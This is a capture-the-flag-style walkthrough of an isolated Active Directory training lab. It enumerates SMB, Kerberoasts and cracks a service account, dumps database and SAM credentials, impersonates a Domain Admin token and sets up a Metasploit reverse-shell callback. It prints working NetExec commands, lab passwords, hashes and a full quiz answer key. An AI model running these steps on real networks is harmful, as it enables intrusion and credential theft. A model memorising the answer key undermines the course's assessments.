# HAL – NetExec: Full Walkthrough

**Platform:** Just Hacking Training (JHT)  
**Room / Lab:** HAL – NetExec  
**Module:** Starting Bloodhound → Impersonating an Admin  
**Format:** Hack-Along (HAL) with John Hammond  
**Lab date:** 2026-12-30  
**Attacker:** Kali Linux, VPN IP `10.200.154.2`  
**Domain:** `netexec.lab`

> This is an original walkthrough of an isolated, authorized JHT training lab. All credentials, hashes, and ZIP files in this repository belong to that disposable lab. Do not reuse any of them outside it.

## Lab overview and goal

The lab is a small Active Directory enterprise with a domain controller, a file server, and a SQL server. The goal of the module is to use NetExec and BloodHound to move from an initial domain user to File Server administrative access, impersonate an administrator, and finally obtain a callback and complete the lab.

The full sidebar has **26 entries**. Starting Bloodhound is entry 11, not entry 8. The lab was completed **end-to-end through lesson 26**. The lesson 21 answer is `johna`: a live FS01 session from `10.1.91.233` (`DC01`) appeared as `NETEXEC\johna` over RDP, and NetExec listed a High-integrity `NETEXEC/johna` token. Impersonating token 7 returned `netexec\johna`; the lesson 22–26 payload chain then produced a Metasploit callback as `netexec\johna` on `fs01` with `NETEXEC\Domain Admins` membership.

The lab link was intermittent during the first attempts (FS01 filtered for several minutes at a time), so the capture includes an initial blocked session (LSA cached `johna` DCC2) followed by the successful live continuation once the RDP session from DC01 appeared. See [`CONTINUATION.md`](CONTINUATION.md) for the full run log, modern NetExec module syntax, and fallback options.

## Environment

| Host | IP | Role | Relevant ports / notes |
|---|---|---|---|
| Kali | `10.200.154.2` | Attacker | VPN address; NetExec, Impacket, Hashcat, BloodHound CE |
| DC01 | `10.1.91.233` | Domain Controller | DNS 53, LDAP 389, SMB 445; SMB signing enabled; null auth allowed |
| FS01 | `10.1.131.22` | File Server | SMB 445; SMB signing disabled; null auth allowed |
| SQL01 | `10.1.175.26` | SQL Server | MSSQL 1433; SQL Server 2016 / MSSQL 2022 RTM 16.0.1000 |
| ADCS01 | `adcs01.netexec.lab` | Enterprise CA host | Named by BloodHound ADCS collection; not part of the initial three-host map |

### Credentials and access

| User | Password | How obtained | Access proved |
|---|---|---|---|
| `johnh` | `plzsubscribe` | Leaked in the SMB user description | Domain user |
| `sqlsvc` | `letme1n` | Kerberoasted TGS-REP for `MSSQLSvc/fs01.netexec.lab:1433`, cracked with Hashcat mode 13100 | MSSQL login on SQL01 |
| `benjaminm` | `w5gzI6&xx%aBqZC^GZ` | Plaintext row in SQL01 `users.dbo.credentials` | Member of `FSAdmins`; local administrator on FS01 (`Pwn3d!`) |
| `johna` | Not recovered (DCC2 cached on FS01) | Live `--loggedon-users`/`--qwinsta`: RDP from DC01 (`10.1.91.233`); FS01 LSA secrets cached `DCC2`; Domain Admins | Lesson 21 answer; impersonated via token ID 7 (`-M impersonate`) to get a reverse-shell callback on FS01 |

## Attack chain

```mermaid
flowchart LR
    A["johnh:plzsubscribe<br/>SMB user description"] --> B["SMB shares on FS01<br/>Everyone / Secret"]
    B --> C["BloodHound collection<br/>33 templates, 1 CA"]
    C --> D["Kerberoast sqlsvc<br/>TGS-REP RC4"]
    D --> E["hashcat -m 13100<br/>letme1n"]
    E --> F["MSSQL on SQL01<br/>sqlsvc login"]
    F --> G["users.dbo.credentials<br/>benjaminm plaintext"]
    G --> H["FSAdmins member<br/>local admin on FS01"]
    H --> I["FS01 Pwn3d!<br/>SAM and LSA dumped"]
    I --> J["LSA cached credentials<br/>johna DCC2 on FS01"]
    J --> K["Lesson 21: live RDP session<br/>NETEXEC\\johna from DC01"]
    K --> L["Impersonate token 7<br/>whoami -> netexec\\johna"]
    L --> M["msfvenom payload + HTTP + Metasploit handler"]
    M --> N["Callback: fs01 as johna<br/>Domain Admins, High integrity"]
    N --> O["Lesson 26: You win!"]
```

## Lesson map

| # | Sidebar lesson | Status | Short result |
|---:|---|---|---|
| 1 | Introduction | Complete | Orientation only |
| 2 | JHT Support | Complete | No lab action |
| 3 | NetExec Overview | Complete | Tool background |
| 4 | Lab Virtual Machines | Complete | Kali, DC01, FS01, SQL01 |
| 5 | VM Control Panel | Complete | Lab start/stop only |
| 6 | Enumerating Hosts | Complete | Three SMB hosts identified |
| 7 | Finding SMB Shares | Complete | `johnh` can read `Everyone` and `Secret`; null share enum is denied |
| 8 | Dumping Share Contents | Complete | `Everyone` empty; `Secret\note.txt` is a decoy note |
| 9 | Finding Users | Complete | 26 users; `johnh` password leaked in description |
| 10 | Validating Credentials | Complete | `johnh:plzsubscribe` valid on DC01 |
| 11 | Starting Bloodhound | Complete | BloodHound CE at `http://localhost:8080` |
| 12 | Setting up DNS (unnecessary) | Skipped | Only DC01 has DNS open; lab DNS already works |
| 13 | Bloodhound Loot via NetExec | Complete | ZIP with 33 certificate templates and one Enterprise CA |
| 14 | Finding Kerberoastable Users | Complete | `sqlsvc` has an SPN; `krbtgt` is skipped |
| 15 | Kerberoasting with NetExec | Complete | RC4 TGS-REP hash for `sqlsvc` |
| 16 | Cracking the Hash | Complete | `sqlsvc:letme1n` |
| 17 | Accessing the Database | Complete | MSSQL login on SQL01 |
| 18 | Dumping Data | Complete | `users.credentials` → `benjaminm` |
| 19 | Revisiting Bloodhound | Complete | `benjaminm` is in `FSAdmins` |
| 20 | Owning FS01 | Complete | `benjaminm` is local admin on FS01; SAM dumped |
| 21 | Impersonating an Admin | Complete | Answer `johna`; live RDP session from DC01; token 7 impersonation returned `netexec\johna` |
| 22 | Reverse Shell Payload Setup | Complete | `msfvenom windows/x64/shell_reverse_tcp` → `hal-shell.exe` (7,680 bytes) |
| 23 | Metasploit Listener Setup | Complete | `multi/handler` on `10.200.154.2:4444` |
| 24 | Hosting Our Payload | Complete | `python3 -m http.server 8080`; FS01 downloaded `hal-shell.exe` |
| 25 | Getting our Callback | Complete | Shell session 1 opened from `10.1.131.22`; `whoami` = `netexec\johna`, `hostname` = `fs01` |
| 26 | You win! | Complete | `NETEXEC\Domain Admins` + `BUILTIN\Administrators`, High integrity on FS01 |

## Complete Answer Key

The full lesson-by-lesson answer key with detailed sources is in [`answers.txt`](answers.txt).

### Course Quiz Answers (14 Exact Questions)

These are all 14 free-text quiz questions in the JHT HAL - NetExec course, with the accepted answers. The course uses fuzzy matching; where the recorded submission differed, it is noted below.

| Lesson | Exact course question | Accepted answer | Evidence |
|---:|---|---|---|
| 7 | What is the name of the non-default share that you have READ access to as a guest? | `Everyone` | [`users-policy-shares.txt`](evidence/01-orientation-and-enumeration/users-policy-shares.txt) |
| 7 | What is the name of the non-default share that you DO NOT have access to as a guest? | `Secret` | [`users-policy-shares.txt`](evidence/01-orientation-and-enumeration/users-policy-shares.txt) |
| 8 | What is the absolute path of the directory that share-file metadata gets saved to? Do not include the JSON filename. | `/tmp/nxc_spider_plus` | [`share-contents.txt`](evidence/01-orientation-and-enumeration/share-contents.txt) |
| 9 | What is the username for the user that has a leaked password in the description field? Enter just the username in the first name, last initial format that is used throughout the environment. | `johnh` | [`users-policy-shares.txt`](evidence/01-orientation-and-enumeration/users-policy-shares.txt) |
| 9 | What is this user's password, as noted in the description field? | `plzsubscribe` | [`users-policy-shares.txt`](evidence/01-orientation-and-enumeration/users-policy-shares.txt) |
| 9 | What is the hostname of the machine that returned the list of users? | `DC01` | [`hosts-and-shares.txt`](evidence/01-orientation-and-enumeration/hosts-and-shares.txt) |
| 14 | What irregular domain user is found kerberoastable, from Bloodhound's search? | `sqlsvc@netexec.lab` (case-insensitive; submitted `SQLSVC@NETEXEC.LAB`) | [`kerberoastable.txt`](evidence/03-kerberoasting-and-mssql/kerberoastable.txt) |
| 16 | What is the plaintext password cracked by John the Ripper? | `letme1n` (course stored answer; submitted `letmein` accepted by fuzzy matching) | [`kerberoast-and-crack.txt`](evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt) |
| 18 | What is the name of the non-default database that piques our interest? | `users` | [`mssql.txt`](evidence/03-kerberoasting-and-mssql/mssql.txt) |
| 18 | What is the name of the single table inside of this database? | `credentials` | [`mssql.txt`](evidence/03-kerberoasting-and-mssql/mssql.txt) |
| 18 | What is the username of the newly discovered account? | `benjaminm` | [`mssql.txt`](evidence/03-kerberoasting-and-mssql/mssql.txt) |
| 18 | What is the password of the newly discovered account? | `w5gzI6&xx%aBqZC^GZ` | [`mssql.txt`](evidence/03-kerberoasting-and-mssql/mssql.txt) |
| 19 | What's the name of the domain group that this newly compromised domain user is a part of? Remember this for later! | `FSAdmins` | [`ldap-memberships.txt`](evidence/04-fs01/ldap-memberships.txt) |
| 21 | What is the username of the logged in user from the domain controller? | `johna` | [`live-johna-logon.txt`](evidence/05-impersonation/live-johna-logon.txt) |

### Lesson-by-Lesson Answer Key

| Lesson | Answer / result | Evidence |
|---:|---|---|
| 1 | Introduction — orientation only; no scored answer | This walkthrough |
| 2 | JHT Support — orientation only; no lab action or scored answer | This walkthrough |
| 3 | NetExec Overview — tool background only; no scored answer | This walkthrough |
| 4 | Kali `10.200.154.2`; DC01 `10.1.91.233`; FS01 `10.1.131.22`; SQL01 `10.1.175.26`; domain `netexec.lab`; no scored answer | [`hosts-and-shares.txt`](evidence/01-orientation-and-enumeration/hosts-and-shares.txt) |
| 5 | VM Control Panel — start, stop, and reset disposable lab VMs; no scored answer | This walkthrough |
| 6 | DC01 `10.1.91.233` (DC, signing True, SMBv1 False); FS01 `10.1.131.22` (signing False, SMBv1 False); SQL01 `10.1.175.26` (Windows Server 2016, signing False, SMBv1 True) | [`hosts-and-shares.txt`](evidence/01-orientation-and-enumeration/hosts-and-shares.txt) |
| 7 | Null share enumeration denied `STATUS_ACCESS_DENIED`; FS01 shares `ADMIN$`, `C$`, `Everyone` READ, `IPC$` READ, `Secret` READ,WRITE | [`hosts-and-shares.txt`](evidence/01-orientation-and-enumeration/hosts-and-shares.txt), [`users-policy-shares.txt`](evidence/01-orientation-and-enumeration/users-policy-shares.txt) |
| 8 | `Everyone` empty; `Secret` contains `note.txt` (39 bytes): `Remember to unmount the secret share!` | [`share-contents.txt`](evidence/01-orientation-and-enumeration/share-contents.txt), [`secret-note.txt`](evidence/01-orientation-and-enumeration/secret-note.txt) |
| 9 | 26 users; `johnh` description leaks `plzsubscribe`; `johna` description is `John Admin`; no minimum length, complexity, or lockout threshold | [`users-policy-shares.txt`](evidence/01-orientation-and-enumeration/users-policy-shares.txt) |
| 10 | `johnh:plzsubscribe` valid on DC01; no `Pwn3d!`, so not local admin | [`users-policy-shares.txt`](evidence/01-orientation-and-enumeration/users-policy-shares.txt) |
| 11 | BloodHound CE at `http://localhost:8080`; login `bloodhound-admin` / `bloodhound-password`; no data before import | This walkthrough |
| 12 | DNS setup skipped; DNS already worked; only DC01 has TCP 53 open; collection used `--dns-server 10.1.91.233` | [`bloodhound-collection.txt`](evidence/02-bloodhound/bloodhound-collection.txt) |
| 13 | BloodHound collection completed; 33 certificate templates and 1 Enterprise CA | [`bloodhound-collection.txt`](evidence/02-bloodhound/bloodhound-collection.txt), [`adcs-offline-review.txt`](evidence/06-continuation/adcs-offline-review.txt) |
| 14 | Kerberoastable user `sqlsvc`; SPN `MSSQLSvc/fs01.netexec.lab:1433`; `krbtgt` is disabled and skipped | [`kerberoast-and-crack.txt`](evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt) |
| 15 | NetExec returned one RC4 TGS-REP hash for `sqlsvc` (Hashcat mode 13100 format) | [`kerberoast-and-crack.txt`](evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt), [`kerberoastable.txt`](evidence/03-kerberoasting-and-mssql/kerberoastable.txt) |
| 16 | Cracked plaintext password `letme1n`, giving `sqlsvc:letme1n` | [`kerberoast-and-crack.txt`](evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt) |
| 17 | SQL01 at `10.1.175.26:1433`; SQL Server 2022 RTM `16.0.1000`; `sqlsvc:letme1n` valid; FS01 is not the MSSQL endpoint | [`mssql.txt`](evidence/03-kerberoasting-and-mssql/mssql.txt) |
| 18 | Non-default database `users`; table `credentials`; row `benjaminm` / `w5gzI6&xx%aBqZC^GZ` | [`mssql.txt`](evidence/03-kerberoasting-and-mssql/mssql.txt) |
| 19 | `benjaminm` belongs to `FSAdmins`; `johna` and `Administrator` belong to `Domain Admins` | [`ldap-memberships.txt`](evidence/04-fs01/ldap-memberships.txt) |
| 20 | `benjaminm` is local admin on FS01 (`Pwn3d!`); local Administrators: `Administrator`, `NETEXEC\Domain Admins`, `NETEXEC\FSAdmins`; 4 SAM hashes dumped | [`fs01-foothold.txt`](evidence/04-fs01/fs01-foothold.txt) |
| 21 | Username `johna`; logged on from DC01 `10.1.91.233`; RDP session ID 2; High-integrity token ID 7; impersonated `whoami` = `netexec\johna` | [`live-johna-logon.txt`](evidence/05-impersonation/live-johna-logon.txt), [`impersonate-whoami.txt`](evidence/06-continuation/impersonate-whoami.txt) |
| 22 | `windows/x64/shell_reverse_tcp`, LHOST `10.200.154.2`, LPORT `4444`; `/tmp/hal-shell.exe`, 7,680 bytes, SHA-256 `d5fa3e095eedb94a065c17c95e0cafd597d27a95fc564f11ff8035ff433eca02` | [`payload-generation.txt`](evidence/06-continuation/payload-generation.txt) |
| 23 | `exploit/multi/handler` with the same payload, LHOST, and LPORT; `ExitOnSession false` | [`handler.rc`](evidence/06-continuation/handler.rc), [`metasploit-callback.txt`](evidence/06-continuation/metasploit-callback.txt) |
| 24 | HTTP server on port `8080`; FS01 downloaded to `C:\Windows\Temp\hal-shell.exe`; triggered via `-M impersonate -o 'TOKEN=7'` | [`http-server.log`](evidence/06-continuation/http-server.log), [`trigger-callback.txt`](evidence/06-continuation/trigger-callback.txt) |
| 25 | Session 1, `shell x64/windows`, from `10.1.131.22:50012`; Windows `10.0.17763.5458`; `whoami` = `netexec\johna`; `hostname` = `fs01`; `NETEXEC\Domain Admins`, `BUILTIN\Administrators`; High integrity | [`metasploit-callback.txt`](evidence/06-continuation/metasploit-callback.txt) |
| 26 | Objective complete; no separate flag was captured beyond the callback and system proof | [`metasploit-callback.txt`](evidence/06-continuation/metasploit-callback.txt) |

---

## Lesson 1–5 — Introduction, support, overview, VMs, and VM control

These lessons contain no attack command. They introduce the NetExec tool, the JHT support process, and the browser-controlled virtual machines. The hosts used in the rest of this walkthrough are DC01 (`10.1.91.233`), FS01 (`10.1.131.22`), and SQL01 (`10.1.175.26`).

## Lesson 6 — Enumerating Hosts

**Why:** NetExec can identify Windows hosts, hostnames, domains, SMB signing, SMBv1, null-auth support, and whether a host is a domain controller — all without credentials.

```bash
nxc smb 10.1.91.233 10.1.131.22 10.1.175.26
```

Representative output:

```text
SMB  10.1.131.22  445  FS01   [*] Windows 10 / Server 2019 Build 17763 x64 (name:FS01) (domain:netexec.lab) (signing:False) (SMBv1:False) (Null Auth:True)
SMB  10.1.91.233  445  DC01   [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:netexec.lab) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB  10.1.175.26  445  SQL01  [*] Windows Server 2016 Datacenter 14393 (name:SQL01) (domain:netexec.lab) (signing:False) (SMBv1:True)
```

**Findings:** FS01 and SQL01 do not require SMB signing; DC01 does. All three expose SMB, although SQL01 is primarily used through TCP 1433. Full output: [`evidence/01-orientation-and-enumeration/hosts-and-shares.txt`](evidence/01-orientation-and-enumeration/hosts-and-shares.txt).

## Lesson 7 — Finding SMB Shares

**Why:** Null authentication was accepted, but it did not grant share enumeration. Validating with the leaked domain user `johnh` gave a useful share list.

```bash
nxc smb 10.1.91.233 -u '' -p '' --shares
nxc smb 10.1.131.22 -u '' -p '' --shares
nxc smb 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --shares
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --shares
```

Null-auth result on both hosts:

```text
[-] Error enumerating shares: STATUS_ACCESS_DENIED
```

FS01 shares as `johnh`:

```text
Share      Permissions   Type      Remark
ADMIN$                   DISKTREE  Remote Admin
C$                       DISKTREE  Default share
Everyone   READ          DISKTREE  Everyone can access
IPC$       READ          IPC       Remote IPC
Secret     READ,WRITE    DISKTREE  This share stores secrets. No peeking
```

**Finding:** `Everyone` and `Secret` are readable by an ordinary domain user. `Secret` is the obvious next target.

## Lesson 8 — Dumping Share Contents

**Why:** Listing share contents confirms whether the readable shares contain files worth downloading.

```bash
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --share Everyone --dir
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --share Secret --dir
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --share Secret --get-file note.txt /tmp/note.txt
cat /tmp/note.txt
```

Representative output:

```text
Everyone: only . and ..
Secret:   fr--  39  Sun Mar 10 01:54:19 2024  note.txt
[+] File 'note.txt' was downloaded to '/tmp/note.txt'
```

`note.txt` contains:

```text
Remember to unmount the secret share!
```

**Conclusion:** This was a dead end and likely a hint to clean up after mounting the share. It did not contain credentials. Evidence: [`share-contents.txt`](evidence/01-orientation-and-enumeration/share-contents.txt) and [`secret-note.txt`](evidence/01-orientation-and-enumeration/secret-note.txt).

## Lesson 9 — Finding Users

**Why:** Anonymous SMB user enumeration can expose account descriptions and password policy. No lockout threshold means cautious validation will not lock out accounts, but brute force was still unnecessary.

```bash
nxc smb 10.1.91.233 -u '' -p '' --users
nxc smb 10.1.91.233 -u '' -p '' --pass-pol
```

Representative output:

```text
johna      2024-03-08 00:23:36  0  John Admin
johnh      2024-03-09 01:52:35  0  John Hammond (Password : plzsubscribe)
...
sqlsvc     2024-03-09 05:14:05  0
[*] Enumerated 26 local users: NETEXEC

Minimum password length: None
Password Complexity Flags: 000000
Account Lockout Threshold: None
```

**Finding:** The `johnh` description leaks the plaintext password `plzsubscribe`. `johna` is described as “John Admin” and later confirmed as a Domain Admin. Evidence: [`users-policy-shares.txt`](evidence/01-orientation-and-enumeration/users-policy-shares.txt).

## Lesson 10 — Validating Credentials

**Why:** Always test a discovered credential against the relevant service and distinguish valid credentials from command execution rights.

```bash
nxc smb 10.1.91.233 -u 'johnh' -p 'plzsubscribe'
```

Output:

```text
[+] netexec.lab\johnh:plzsubscribe
```

There is no `(Pwn3d!)` marker, so `johnh` is a valid domain user but not a local administrator on DC01. Evidence: [`users-policy-shares.txt`](evidence/01-orientation-and-enumeration/users-policy-shares.txt).

## Lesson 11 — Starting BloodHound

BloodHound Community Edition is pre-running at `http://localhost:8080`. The walkthrough login is `bloodhound-admin` / `bloodhound-password`. Before importing loot the interface has no data.

I treated “No Data Available” as expected, not as an error. The existing browser profile already contained the authenticated BloodHound session; a fresh automated login attempt returned “Login failed” and was not needed for the collection. No BloodHound UI screenshot is included because the final automated capture did not authenticate successfully; the exported ZIP was analyzed directly instead.

## Lesson 12 — Setting up DNS (unnecessary)

**Why this was skipped:** The lab VMs already resolve `netexec.lab`. Editing `/etc/resolv.conf` on the provided Kali VM breaks name resolution. DNS reachability was checked instead:

```bash
nmap -Pn -p 53 10.1.91.233 10.1.131.22 10.1.175.26 --open
```

Only DC01 (`10.1.91.233`) has TCP 53 open. NetExec’s BloodHound collection was therefore pointed at DC01 with `--dns-server 10.1.91.233`.

## Lesson 13 — Bloodhound Loot via NetExec

**Why:** NetExec can collect users, groups, ACLs, trusts, sessions, local-admin relationships, and ADCS information and package it as a BloodHound-compatible ZIP.

```bash
nxc ldap 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --bloodhound --collection All --dns-server 10.1.91.233
```

Representative output:

```text
LDAP  10.1.91.233  389  DC01  Resolved collection methods: acl, adcs, container, dcom, group, localadmin, loggedon, objectprops, psremote, rdp, session, trusts
LDAP  10.1.91.233  389  DC01  Bloodhound data collection completed in 1M 2S
LDAP  10.1.91.233  389  DC01  Collecting ADCS data (CertiHound)...
LDAP  10.1.91.233  389  DC01  Found 33 certificate templates
LDAP  10.1.91.233  389  DC01  Found 1 Enterprise CAs
LDAP  10.1.91.233  389  DC01  Compressing output into /home/shrdx/.nxc/logs/DC01_10.1.91.233_2026-12-30_112716_bloodhound.zip
```

The recaptured ZIP is committed at [`evidence/02-bloodhound/DC01_10.1.91.233_2026-12-30_112716_bloodhound.zip`](evidence/02-bloodhound/DC01_10.1.91.233_2026-12-30_112716_bloodhound.zip). Evidence: [`bloodhound-collection.txt`](evidence/02-bloodhound/bloodhound-collection.txt).

## Lesson 14 — Finding Kerberoastable Users

**Why:** An account with a service principal name can have a TGS-REP requested by any domain user. That ticket is encrypted with the service account’s password-derived key and can be cracked offline.

The BloodHound ZIP data shows:

```text
SQLSVC@NETEXEC.LAB  SPN: MSSQLSvc/fs01.netexec.lab:1433
KRBTGT@NETEXEC.LAB  SPN: kadmin/changepw  (disabled built-in account)
```

**Lesson answer:** `sqlsvc` is the Kerberoastable user. The SPN references `fs01.netexec.lab`, but the password was accepted by SQL01 at `10.1.175.26`. That is a lab configuration detail; do not assume the hostname suffix and IP belong to the same VM.

## Lesson 15 — Kerberoasting with NetExec

**Why:** NetExec can request the TGS-REP and print the hash in Hashcat mode 13100 format (`$krb5tgs$23$`, RC4).

```bash
nxc ldap 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --kerberoasting ./kerberoastable.txt
```

Representative output:

```text
[*] Skipping disabled account: krbtgt
[*] Total of records returned 1
[*] sAMAccountName: sqlsvc, memberOf: [], pwdLastSet: 2024-03-09 10:44:05.064368, lastLogon: 2024-03-09 10:48:13.041804
$krb5tgs$23$*sqlsvc$NETEXEC.LAB$netexec.lab\sqlsvc*$13f57b1512b85baa...
```

**Lesson answer:** the Kerberoastable user is `sqlsvc`. The hash is very long and is truncated above for readability; the full captured hash is in [`kerberoast-and-crack.txt`](evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt) and [`evidence/artifacts/kerberoastable.txt`](evidence/artifacts/kerberoastable.txt).

## Lesson 16 — Cracking the Hash

**Why:** Hashcat mode `13100` is Kerberos 5 TGS-REP etype 23 (RC4-HMAC). Because the service account uses a weak password, a standard wordlist cracks it immediately.

```bash
hashcat -m 13100 --potfile-disable --quiet evidence/03-kerberoasting-and-mssql/kerberoastable.txt /usr/share/wordlists/rockyou.txt
```

Representative final line (hash shortened here):

```text
$krb5tgs$23$*sqlsvc$NETEXEC.LAB$netexec.lab\sqlsvc*$13f57b1512b85baa...:letme1n
```

**Lesson answer:** `letme1n`.

The lesson’s John command was:

```bash
john --format=krb5tgs --wordlist=/usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt kerberoastable.txt
```

It produces the same plaintext. The first recorded hashcat run from the learner’s session completed in roughly three seconds; the recaptured `--quiet` run does not print timing, so the timing claim comes from the original session notes. Evidence: [`kerberoast-and-crack.txt`](evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt).

## Lesson 17 — Accessing the Database

**Why:** Kerberoasting gave SQL service credentials. NetExec can validate them against MSSQL; Impacket gives an interactive SQL shell.

```bash
nxc mssql 10.1.175.26 -u 'sqlsvc' -p 'letme1n'
impacket-mssqlclient netexec.lab/sqlsvc:letme1n@10.1.175.26 -windows-auth
```

Representative output:

```text
MSSQL  10.1.175.26  1433  SQL01  [*] Windows Server 2016 Build 14393 (2022 RTM 16.0.1000) (name:SQL01) (domain:netexec.lab)
MSSQL  10.1.175.26  1433  SQL01  [+] netexec.lab\sqlsvc:letme1n

Impacket v0.13.1
SQL (netexec\sqlsvc  guest@master)>
```

**Note:** `10.1.175.26` is SQL01. `10.1.131.22` is FS01 and does not expose MSSQL.

## Lesson 18 — Dumping Data

**Why:** The SQL login may be able to read application databases. `enum_db` lists databases; the non-default database is where application data lives.

```text
enum_db
use users
SELECT name FROM sys.tables;
SELECT * FROM credentials;
```

Representative output:

```text
name     is_trustworthy_on
master           0
tempdb           0
model            0
msdb             1
users            0

name
-----------
credentials

username     password
------------ ---------------------
b'benjaminm' b'w5gzI6&xx%aBqZC^GZ'
```

**Lesson answers:** the non-default interesting database is `users`; its table is `credentials`. The row gives `benjaminm:w5gzI6&xx%aBqZC^GZ`. Evidence: [`mssql.txt`](evidence/03-kerberoasting-and-mssql/mssql.txt).

## Lesson 19 — Revisiting Bloodhound

**Why:** The new credential should be checked for group membership and administrative relationships, both in BloodHound and directly over LDAP.

```bash
nxc ldap 10.1.91.233 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --query '(sAMAccountName=benjaminm)' 'memberOf'
nxc ldap 10.1.91.233 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --query '(sAMAccountName=johna)' 'memberOf'
```

Output:

```text
[+] Response for object: CN=Benjamin Miller,CN=Users,DC=netexec,DC=lab
memberOf  CN=FSAdmins,CN=Users,DC=netexec,DC=lab

[+] Response for object: CN=John Admin,CN=Users,DC=netexec,DC=lab
memberOf  CN=Domain Admins,CN=Users,DC=netexec,DC=lab
```

**Lesson answer:** `benjaminm` belongs to the domain group `FSAdmins`. Evidence: [`ldap-memberships.txt`](evidence/04-fs01/ldap-memberships.txt).

## Lesson 20 — Owning FS01

**Why:** `FSAdmins` is a member of FS01’s local `Administrators` group. Membership in that domain group therefore makes `benjaminm` a local administrator on FS01, allowing remote command execution and local secret dumping.

```bash
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ'
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --shares
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -X 'net localgroup Administrators'
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --loggedon-users
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --sam
```

Representative output:

```text
[+] netexec.lab\benjaminm:w5gzI6&xx%aBqZC^GZ (Pwn3d!)

Members
Administrator
NETEXEC\Domain Admins
NETEXEC\FSAdmins

NETEXEC\FS01$  logon_server:

Administrator:500:aad3b435b51404eeaad3b435b51404ee:b90ce5baaba57c28a7b91c88f1adcb98:::
Guest:501:...
DefaultAccount:503:...
WDAGUtilityAccount:504:...
[+] Added 4 SAM hashes to the database
```

**Finding:** `benjaminm` owns FS01. The local SAM hashes were not immediately useful; the `Administrator` hash belongs to the local account and was not reused to obtain a domain-controller shell.

Evidence: [`fs01-foothold.txt`](evidence/04-fs01/fs01-foothold.txt).

## Lesson 21 — Impersonating an Admin

**Why:** NetExec’s `--loggedon-users` uses the Workstation Service to list interactive users and their logon server. If a domain administrator is logged on from DC01, NetExec can list that token and impersonate it.

Two captures exist for this lesson because the lab link was intermittent:

1. **Blocked capture (2026-12-30):** `--loggedon-users` returned only `NETEXEC\FS01$`, `--qwinsta` showed no user, and BloodHound’s sessions were empty. FS01 LSA secrets however contained cached `DCC2` credentials for `labadmin`, `benjaminm`, and especially `johna`, and LDAP/BloodHound confirmed `johna` is in `Domain Admins`. That identified `johna` as the answer before a live session appeared.
2. **Live verified capture (2026-12-31, after the lab link returned):** `NETEXEC\johna` was logged on to FS01 via RDP from `10.1.91.233` (DC01). NetExec listed a High-integrity `NETEXEC/johna` token (ID 7), and impersonating it returned `netexec\johna`.

```bash
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --loggedon-users
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --qwinsta
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --lsa
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -M impersonate
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -M impersonate -o 'TOKEN=7' 'EXEC=whoami'
```

Live output:

```text
$ nxc smb 10.1.131.22 -u "benjaminm" -p "..." --loggedon-users
SMB  10.1.131.22  445  FS01  [+] netexec.lab\benjaminm:w5gzI6&xx%aBqZC^GZ (Pwn3d!)
SMB  10.1.131.22  445  FS01  NETEXEC\johna                     logon_server: DC01
SMB  10.1.131.22  445  FS01  NETEXEC\FS01$                     logon_server:

$ nxc smb 10.1.131.22 -u "benjaminm" -p "..." --qwinsta
SMB  10.1.131.22  445  FS01  SESSIONNAME  USERNAME       ID  IPv4 Address  STATE   ...
SMB  10.1.131.22  445  FS01  RDP-Tcp#0    NETEXEC\johna  2   10.1.91.233   Active  ...

$ nxc smb 10.1.131.22 -u "benjaminm" -p "..." -M impersonate
IMPERSONATE  10.1.131.22  445  FS01  [*] Listing available primary tokens
IMPERSONATE  10.1.131.22  445  FS01  Primary token ID: 7   High   NETEXEC/johna
IMPERSONATE  10.1.131.22  445  FS01  Primary token ID: 10  Medium NETEXEC/johna
IMPERSONATE  10.1.131.22  445  FS01  Primary token ID: 14  Low    NETEXEC/johna
IMPERSONATE  10.1.131.22  445  FS01  [+] Impersonate binary successfully deleted

$ nxc smb 10.1.131.22 -u "benjaminm" -p "..." -M impersonate -o 'TOKEN=7' 'EXEC=whoami'
IMPERSONATE  10.1.131.22  445  FS01  [*] Executing whoami as NETEXEC/johna
IMPERSONATE  10.1.131.22  445  FS01  netexec\johna
IMPERSONATE  10.1.131.22  445  FS01  [+] Impersonate binary successfully deleted
```

> **Syntax note:** In this lab’s NetExec `1.6.0`, impersonation of local tokens is the `-M impersonate` module (`TOKEN=<id> EXEC=<command>`). `--impersonate <user>` is not a core SMB flag in this build. The `schtask_as` module (`-M schtask_as -o USER=johna CMD=whoami`) is an alternative that creates a scheduled task as the logged-on user.

### Lesson question

> What is the username of the logged in user from the domain controller?

**Lesson answer:** `johna`.

